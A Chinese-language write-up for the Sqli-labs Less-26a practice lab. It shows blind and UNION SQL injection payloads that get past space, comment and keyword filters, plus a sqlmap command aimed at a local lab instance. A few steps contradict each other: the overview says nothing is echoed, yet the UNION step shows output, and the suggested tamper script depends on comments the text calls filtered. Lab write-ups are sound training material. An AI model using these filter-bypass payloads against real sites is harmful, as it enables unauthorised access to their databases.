---
title: Sqli-labs Less-26a Writeup
date: 2026-12-03
categories: 渗透测试
tags: [Sqli-labs, SQL注入, Web, WAF绕过, 盲注]
---
## 一、 漏洞概述
- **关卡**：Less-26a
- **漏洞类型**：极度过滤下的 GET 盲注（Heavily Filtered Blind SQL Injection）
- **注入点**：GET 参数 `id`
- **闭合方式**：括号 `)` （数字型，无引号）
- **过滤机制**：同 Less-26，过滤了空格、注释符、`and`、`or`、`*`。
- **页面回显**：无报错、无数据回显。条件为真时显示 `You are in...`。

## 二、 渗透测试过程

### 1. 探测注入类型与过滤机制
访问 Less-26a，输入 `?id=1` 正常。
输入 `?id=1'`，页面正常且无报错，说明**没有单引号闭合**，属于数字型注入。
结合源码分析，后端的 SQL 语句大致为：`SELECT * FROM users WHERE id=($id) LIMIT 0,1`。
因此，我们需要使用 `)` 来闭合前面的括号。

测试过滤机制，输入 `?id=1 and 1=1` 页面异常（`and` 被过滤），输入 `?id=1 && 1=1` 页面报错（空格导致语法错误）。

### 2. 空格与注释符的绕过
- **绕过空格**：使用 `%0a`（换行）或 `%09`（Tab）代替空格。
- **绕过注释符**：由于没有单引号且注释符失效，我们直接使用括号闭合，并利用逻辑运算让后面的 `LIMIT 0,1` 合理存在。或者利用 `||` 拼接。

**测试真假条件**：
- **真**：`?id=1)%0a&&%0a1=1` （页面显示 `You are in...`）
- **假**：`?id=1)%0a&&%0a1=2` （页面空白）

### 3. 布尔盲注猜解数据（不使用注释符）
因为没有回显，我们需要利用 `length()` 和 `ascii(substr())` 来构造真假条件。

- **判断数据库名长度**：
  ```sql
  ?id=1)%0a&&%0a(length(database())=8)
```

（页面正常，说明长度为 8）

· 猜解数据库名首字母：
  ```sql
  ?id=1)%0a&&%0a(ascii(substr(database(),1,1))>100)
  ```

### 4. 利用 UNION 联合查询（无需注释符）

虽然过滤了注释符，但 UNION SELECT 依然可用。我们只需闭合括号，并让 LIMIT 0,1 正常生效即可。

· Payload：
  ```sql
  ?id=-1)%0aunion%0aselect%0a1,2,database()
  ```
  (注：原句变成了 SELECT * FROM users WHERE id=(-1) union select 1,2,database() LIMIT 0,1，依然能完美执行并回显！)
· 获取表名（注意 infoorrmation_schema 的双写绕过）：
  ```sql
  ?id=-1)%0aunion%0aselect%0a1,2,group_concat(table_name)%0afrom%0ainfoorrmation_schema.tables%0awhere%0atable_schema='security'
  ```

## 三、 自动化利用 (SQLMap)

强烈建议使用 SQLMap，因为手工盲注在这个过滤级别下太费劲了。

```bash
# 使用 tamper 脚本处理空格和关键字
sqlmap -u "http://localhost/sqli-labs-master/Less-26a/?id=1" --technique=BEU --tamper=space2comment --batch --current-db
```

## 四、 通关 Payload 汇总

测试目的 Payload (GET 请求) 说明
测试真值 ?id=1)%0a&&%0a1=1 ) 闭合，%0a 替代空格
测试假值 ?id=1)%0a&&%0a1=2 页面空白
报错/联合查询 ?id=-1)%0aunion%0aselect%0a1,2,database() 利用括号闭合，无需注释符
获取表名 ?id=-1)%0aunion%0aselect%0a1,2,group_concat(table_name)%0afrom%0ainfoorrmation_schema.tables%0awhere%0atable_schema='security' 双写 or
